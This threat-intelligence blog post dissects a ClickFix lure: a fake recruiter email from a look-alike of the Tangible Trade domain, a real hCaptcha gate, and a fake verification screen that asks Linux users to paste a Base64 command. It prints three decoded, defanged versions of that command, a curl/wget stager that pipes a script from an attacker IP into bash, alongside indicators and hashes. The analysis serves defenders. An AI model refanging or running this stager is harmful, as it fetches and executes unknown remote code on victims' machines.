---
layout: post
title: "Fake Recruiter, Fake CAPTCHA, Real Command"
date: 2026-11-14
categories: [security, threat-intel]
tags: [ClickFix, Social Engineering, Web3 Security]
excerpt: "Anatomy of a ClickFix lure impersonating Tangible Trade, from the recruiter email to the one-line stager."
---

<p class="post-subtitle">Anatomy of a ClickFix lure impersonating Tangible Trade, from the recruiter email to the one-line stager</p>

## TL;DR

On November 11, 2026, I got an unsolicited Senior Software Engineer offer from careers@tangibletrade[.]org. I followed the trail instead of replying.

What I found:

- A look-alike domain registered on November 7, about three and a half days before the email, that copies the pitch of a real crypto project (Tangible Trade, whose own site is tangible[.]trade).
- A genuine hCaptcha gate that also happens to keep automated scanners out.
- A second screen, **Final Verification Step**, telling Linux users to open a terminal and paste a Base64 command.
- A decoded stager that pulls a script from 64[.]204[.]80[.]251 and pipes it straight into bash.

I never ran the command. I never retrieved the second stage, so I can't tell you what it installs. Everything below is labeled by how sure I am. All indicators in this post are defanged ([.] and hxxp). Please keep them that way when you share.

## What I know, what I infer, what I don't

**Confirmed** (I saw it with my own eyes or in a scan):

- The email passed SPF, DKIM and DMARC (policy: none) for tangibletrade[.]org.
- The site shows a real hCaptcha first, then a second screen telling the visitor to run a terminal command.
- The command decodes to a curl/wget pipe into bash, pointing at 64[.]204[.]80[.]251/346/346m.
- The domain was registered on November 7, 2026 (Dynadot), and its page copies the pitch of the real Tangible Trade project.
- The signature's social links point to the real project's X and LinkedIn pages, while the website link and the mailbox use the look-alike domain.

**Likely** (inference, not proof):

- The attacker owns tangibletrade[.]org: the mail was authenticated for it and sent through a hosting account tied to it, so this was not a spoofed message.
- The second screen is shown only after a valid captcha token, which is why scanners never see it.
- The page tailors its instructions to the visitor's OS (the steps I saw were written for Linux).

**Unknown:**

- What stage two does.
- How the six-character code is validated, and whether the server checks it at all.
- Who is behind it. I'm not attributing this to anyone.
- Whether the persona behind the email also has a LinkedIn profile (the email thanks me for "connecting"), and whether the genuine Tangible Trade team knows about this.

## Timeline

- **Nov 7, 2026:** domain registered at Dynadot (16:39 UTC, per whois). urlscan's "3d old" tag agrees.
- **Nov 9:** TLS certificate issued (issuer shown as WR3, valid three months).
- **Nov 11:** the recruiter email arrives (09:10 UTC, sent through Dynadot's hosted mail).
- **Nov 11:** I scan the root URL on VirusTotal and the landing page and /trader-center on urlscan.

The email landed about three and a half days after the domain was registered, and two days after its certificate was issued. That points to a domain set up for this campaign rather than a repurposed one, though I can't prove it.

## 1. The email

The subject was **Senior Software Engineer Position**. The sender, who presented as a co-founder and product manager, wrote from careers@tangibletrade[.]org. Gmail's details panel shows two lines that matter:

- mailed-by: tangibletrade[.]org
- signed-by: tangibletrade[.]org

<figure class="post-figure">
  <img src="../assets/images/posts/fake-recruiter/figure-1.png" alt="Gmail details panel showing mailed-by and signed-by tangibletrade.org">
  <figcaption>Figure 1: Gmail's details panel. Both mailed-by and signed-by show tangibletrade[.]org. Sender name and my address redacted.</figcaption>
</figure>

That means SPF and DKIM both passed for the look-alike domain. This was not a forged message from the real company's infrastructure. Whoever sent it controls the mail setup for tangibletrade[.]org (it was sent from a Dynadot hosted-mail account). SPF and DKIM most likely came as defaults of that hosting package, so they say nothing about the sender's intent. They only mean Gmail had no reason to flag the message as spoofed.

From the full headers:

- Sending server: sender195.webhost.dynadot[.]com (166[.]88[.]19[.]5), Dynadot's hosted-mail service
- SPF: pass for tangibletrade[.]org
- DKIM: two valid signatures, one for webhost.dynadot[.]com and one for tangibletrade[.]org (selector "default")
- DMARC: pass, with the published policy set to p=none (receivers are asked to take no action on failures)
- Received: 01:10 PST on Nov 11, 2026 (09:10 UTC)

The domain and the mail come from the same provider: the domain is registered at Dynadot and the message went out through Dynadot's hosting. That gives one abuse contact for both.

The body is two sentences with no link beyond the signature. It greets me by first name, thanks me for "connecting", says Tangible Trade is hiring a Senior Software Engineer, and invites me to reply. The "thanks for connecting" and "send me a message here" wording reads like a LinkedIn message pasted into an email.

The email carries no attachment and no command, only an inline 400x400 image in the signature. The payload is reached only by visiting the site.

The signature links to Website, LinkedIn and X. In the email's HTML, the Website link points to tangibletrade[.]org, while the [LinkedIn](https://www.linkedin.com/company/tangibletrade) and [X](https://x.com/TangibleTrade) links, which PitchBook also lists as the real project's profiles. The site's footer links to the same two. In other words, the sender borrowed the real company's social presence and paired it with a look-alike website and mailbox. The signature also gives a Chicago location, the same city PitchBook lists for the real company.

<figure class="post-figure">
  <img src="../assets/images/posts/fake-recruiter/figure-2.png" alt="Email signature with co-founder title, careers@tangibletrade.org, Chicago address and social links">
  <figcaption>Figure 2: The email signature (name and phone number redacted).</figcaption>
</figure>

I'm deliberately not naming the sender. Names and titles in lures like this are often invented or borrowed from real people.

## 2. The domain and the page it clones

tangibletrade[.]org resolves to 199[.]36[.]158[.]100, an address in Fastly's network (AS54113). Whois shows it was registered on November 7, 2026 at 16:39 UTC through Dynadot, expiring in November 2027, on Dynadot's own nameservers, with the registrant redacted. urlscan's "3d old" tag agrees.

The landing page is titled **Tangible Trade | RWA Perp DEX** and pitches synthetic perpetual swaps on real-world assets with up to 100x leverage. It has the full furniture of a real startup site: Features, Trader Center, About, Careers, a Launch App button, a footer with info@tangibletrade[.]org, and Terms, Privacy, Refund and Accessibility pages.

The Careers link is the one that matters. It supplies the story for a recruiter email.

<figure class="post-figure">
  <img src="../assets/images/posts/fake-recruiter/figure-3.png" alt="urlscan.io summary for tangibletrade.org showing 3d old tag and Fastly IP">
  <figcaption>Figure 3: urlscan.io summary for tangibletrade[.]org: tagged "3d old", served from a Fastly IP, no classification.</figcaption>
</figure>

The page is a React/Vite single-page app. Its build files are /assets/index-BZVvGsdw.js and /assets/index-DDVEuZ64.css. The hashed names identify this exact build, which makes them useful for finding sibling clones.

The real project lives somewhere else. Its [X account](https://x.com/TangibleTrade), posting since 2025, lists tangible[.]trade as its website, and its [PitchBook profile](https://pitchbook.com/profiles/company/718318-27) gives www[.]tangible[.]trade and a Chicago office. The real site, as indexed, uses the same headline and selling points as the clone (150+ price indexes, a roughly 10 ms index heartbeat) with a contact address at tangible[.]trade. I couldn't load it directly while writing this, so I'm relying on that indexed content. Taken together, tangibletrade[.]org looks like a copy of the real project's pitch on a domain registered days before my email.

One more thing worth knowing: as of November 11, 2026, the [Built In directory profile](https://www.builtinboston.com/company/tangible-trade) for Tangible Trade is unclaimed, and its "View Website" button points to tangibletrade[.]org. Whatever the reason, the look-alike has already reached a third-party listing that job seekers use.

A note on tangible[.]trade. I first assumed the bare domain was the project's site. It showed me a Wix placeholder saying the domain isn't connected to a site. The project's own listings point to the www host instead, so the bare domain is most likely just unconfigured. That is my reading, and the placeholder alone proves nothing about who owns the domain. I'm using the project's X profile and PitchBook listing, not that page, as my reference for the real project.

<figure class="post-figure">
  <img src="../assets/images/posts/fake-recruiter/figure-4.png" alt="Wix placeholder page for tangible.trade saying the domain is not connected to a site">
  <figcaption>Figure 4: tangible[.]trade, the domain I first assumed was the project's site, showing a Wix "not connected" placeholder.</figcaption>
</figure>

## 3. The gate: a real hCaptcha that filters scanners

Visiting /trader-center shows a blurred page with a "Verify you are human" modal. The widget is a real hCaptcha. The iframe loads from newassets.hcaptcha.com with the sitekey e0d4e82e-ad24-4c80-87fa-1e9e32fc5e56, and the host parameter is tangibletrade[.]org.

Two consequences:

1. It builds trust. Most people have solved a hCaptcha a thousand times.
2. It keeps scanners out. An automated scan can't solve it. urlscan captured only the modal, and the scan shows no request to the payload server. The command screen exists on the other side of the captcha.

Sitekeys are public by design, so publishing it is safe. It is tied to an hCaptcha account, which gives hCaptcha a way to act on whoever registered it.

Both urlscan and Google Safe Browsing returned "No classification". For a three-day-old domain, that is expected. It is not evidence the site is safe.

<figure class="post-figure">
  <img src="../assets/images/posts/fake-recruiter/figure-5.png" alt="urlscan summary for /trader-center showing Verify you are human modal, hCaptcha and Cloudflare Bot Management">
  <figcaption>Figure 5: urlscan.io summary for /trader-center: a "Verify you are human" modal, hCaptcha and Cloudflare Bot Management detected, no classification.</figcaption>
</figure>

## 4. The Final Verification Step

I solved the captcha manually. Instead of the Trader Center, I got a second screen titled **Final Verification Step**, with an hCaptcha-branded footer. It tells the visitor to:

1. Open a terminal (press the Super key, type "Terminal", "Command" or "Shell", press Enter).
2. Press Ctrl + Shift + V to paste a command shown on the page.
3. Press Enter.

Below the command sit six empty boxes labeled "Enter the code shown in your terminal."

The steps are written for a Linux desktop (Super key, Ctrl+Shift+V). A Windows-targeted ClickFix page would say Win+R and Ctrl+V. That suggests the page adapts to the visitor's OS. I only saw the Linux version, so treat that as an inference.

No real CAPTCHA asks you to open a terminal. That is the whole tell.

<figure class="post-figure">
  <img src="../assets/images/posts/fake-recruiter/figure-6.png" alt="Final Verification Step screen with a Base64 command and six code-entry boxes">
  <figcaption>Figure 6: The "Final Verification Step" screen shown after solving the hCaptcha at tangibletrade[.]org/trader-center: a Base64 command ending in | base64 -d | bash, a Copy button and six boxes for the code.</figcaption>
</figure>

## 5. What the command does

The command on screen starts with `echo '` followed by a long Base64 string beginning `IyEvYmluL2Jhc2gK...`. The visible end of the command is `| base64 -d | bash`, so pasting it would decode and run the script in one step. I decoded the string as text instead, without executing anything. Below is the result, reformatted for readability and defanged:

```bash
#!/bin/bash

echo '
CODE: 299C4E' && (
  curl -s hxxp://64[.]204[.]80[.]251/346/346m ||
  wget -qO- hxxp://64[.]204[.]80[.]251/346/346m
) | bash
```

What that means:

- **A stager.** It does nothing harmful by itself. It runs whatever the remote server returns.
- **Fallback logic.** curl first, then wget, so it works on most Linux systems.
- **Nothing touches disk and you never see it first.** The response goes straight into bash.
- **The server controls the outcome.** The content can change over time or per visitor.
- **The CODE: line is the social-engineering layer.** It prints a code that the victim is then asked to type back into the six boxes. That makes the step feel like a real verification, and it likely tells the server that someone ran the command. It differs between visits (see below), so it is generated per visit or session. I haven't confirmed how, or whether, the server checks it. Other ClickFix campaigns use fake confirmation codes for the same reason: they create a feeling of a completed, legitimate process.

The Base64 encoding hides the URL from a casual look. It isn't protection, only a delay.

SHA-256 of the Base64 string as copied:

- `4a6aa01a42600d33f26349df51fead49abe6a0cc60ce1b02484144b713b90d8c`

SHA-256 of the decoded script (original bytes, before my reformatting):

- `adbc98f58923d43289d515aecd0f0567d485bd3ce38c973ba929cec846330123`

Further captures. A second Base64 string from the same page decodes to the same stager, with two differences: the printed code is CODE: 068F54 instead of 299C4E, and the echo now runs after the download instead of before it. The payload URL is identical.

```bash
#!/bin/bash

( curl -s hxxp://64[.]204[.]80[.]251/346/346m || wget -qO- hxxp://64[.]204[.]80[.]251/346/346m ) | bash; echo 'CODE: 068F54'
```

Across three captures the code is different every time, so it changes between visits and the page does not serve one fixed command. This capture is defanged here like the first.

SHA-256 of the second Base64 string:

- `31bd5b22bd4b8840eedd8c38d82cad7b758475752b90afb3762e9224749ce07d`

SHA-256 of the second decoded script:

- `37d2df7c1723535dbb76924c6dd97bfd9eac973baacbf590fe59afd6c6f9145e`

A third string, captured when I visited the page again, has the same stager with yet another code:

```bash
#!/bin/bash

( curl -s hxxp://64[.]204[.]80[.]251/346/346m || wget -qO- hxxp://64[.]204[.]80[.]251/346/346m ) | bash; echo 'CODE: 726617'
```

SHA-256 of the third Base64 string:

- `3f141635dd935f5d435898171cdef59b57fef8ddd7bdb61a8bad740b26290f2b`

SHA-256 of the third decoded script:

- `fc0e9955cac5b6d1902003ead77a06c1d70e76c5b5f295a6af301e9533c8aaa1`

## 6. Did I check the payload server?

I submitted hxxp://64[.]204[.]80[.]251/ to VirusTotal. It returned HTTP 200, an empty 0-byte response, and 0/93 detections. I would not read that as clean:

- I scanned the root, not the /346/346m path that matters.
- Brand-new infrastructure usually has no reputation yet.
- Droppers often serve the real payload only to curl and wget clients, or only to specific victims, and show scanners nothing.

<figure class="post-figure">
  <img src="../assets/images/posts/fake-recruiter/figure-7.png" alt="VirusTotal report showing HTTP 200, empty response, and 0 detections">
  <figcaption>Figure 7: VirusTotal report for hxxp://64[.]204[.]80[.]251/ (the root, not the payload path): HTTP 200, empty response, 0/93.</figcaption>
</figure>

I did not fetch or analyze the second stage. That is a deliberate limit, and the reason this post stops where it does.

## 7. Indicators of compromise

All defanged.

**Domains and URLs:**

- tangibletrade[.]org
- tangibletrade[.]org/trader-center
- tangibletrade[.]org/careers
- hxxp://64[.]204[.]80[.]251/346/346m

**IPs:**

- 64[.]204[.]80[.]251 (payload server)
- 199[.]36[.]158[.]100 (front-end, Fastly)
- 166[.]88[.]19[.]5 (mail sender: sender195.webhost.dynadot[.]com, Dynadot hosted mail)

**Email:**

- careers@tangibletrade[.]org
- info@tangibletrade[.]org (listed on the site)
- DKIM signatures: d=tangibletrade[.]org and d=webhost.dynadot[.]com, selector "default"

**Page artifacts:**

- hCaptcha sitekey: e0d4e82e-ad24-4c80-87fa-1e9e32fc5e56
- Build files: /assets/index-BZVvGsdw.js, /assets/index-DDVEuZ64.css
- Command markers (different on each capture): CODE: 299C4E, CODE: 068F54, CODE: 726617

**Behavior:**

- Fake "Final Verification Step" asking the visitor to paste a Base64 command into a terminal, followed by a six-box code entry
- curl ... || wget ... | bash stager

**Registration (whois):**

- Registrar: Dynadot Inc (IANA ID 472)
- Created: 2026-11-07T16:39:39Z, expires 2027-11-07
- Nameservers: ns1.dyna-ns[.]net, ns2.dyna-ns[.]net
- Registrant: redacted

## 8. Not an isolated case

This is not a new idea. [Moonlock Lab](https://moonlock.com/fake-vcs-target-crypto-talent-clickfix-campaign) documented a campaign where fake venture-capital personas approach Web3 professionals on LinkedIn and funnel them to a fake CAPTCHA that has them run clipboard commands in a terminal. Sekoia described [ClickFake Interview](https://www.sekoia.com/blog/clickfake-interview-campaign-by-lazarus), in which fake or impersonated crypto companies use fake job interview sites and ClickFix to install backdoors on job seekers.

The U.S. Federal Trade Commission has warned about the same trick. Its June 2026 consumer alert, [How to spot a CAPTCHA scam](https://consumer.ftc.gov/consumer-alerts/2026/06/how-spot-captcha-scam), describes fake CAPTCHAs that tell visitors to enter a series of key commands (its example is Windows + R, then Ctrl + V, then Enter) and so paste and run hidden malware. Once it's on the device, the FTC says, scammers can quickly steal email logins, mobile banking credentials and any other information they can reach. Its plain point is that a real CAPTCHA never asks you to run commands on your device. The page I found is the Linux version of the same idea: the Super key, a terminal and Ctrl + Shift + V.

I am not attributing this campaign to any group. Nothing I collected links it to them. The tactic is cheap, copyable and everywhere. What this case shows is the same playbook aimed at security and crypto people, with a real project's identity as costume.

## The takeaway

The giveaway wasn't the email, which was polished and properly authenticated. It wasn't the website, which was a convincing clone. It was one instruction: **open a terminal and paste this.** No legitimate verification will ever ask you to do that. If a page reaches for your terminal, close it. If something has already run, the [FTC's advice](https://consumer.ftc.gov/consumer-alerts/2026/06/how-spot-captcha-scam) is to disconnect from the internet, run a security scan to remove the malware, and change your passwords and turn on two-factor authentication from a different device. If you've seen this domain, this IP, or the same page layout under another brand, I'd like to hear from you.

Stay curious. Verify before you execute.


*Originally published on [LinkedIn](https://www.linkedin.com/pulse/fake-recruiter-captcha-real-command-ritik-agarwal-ae8rf/).*
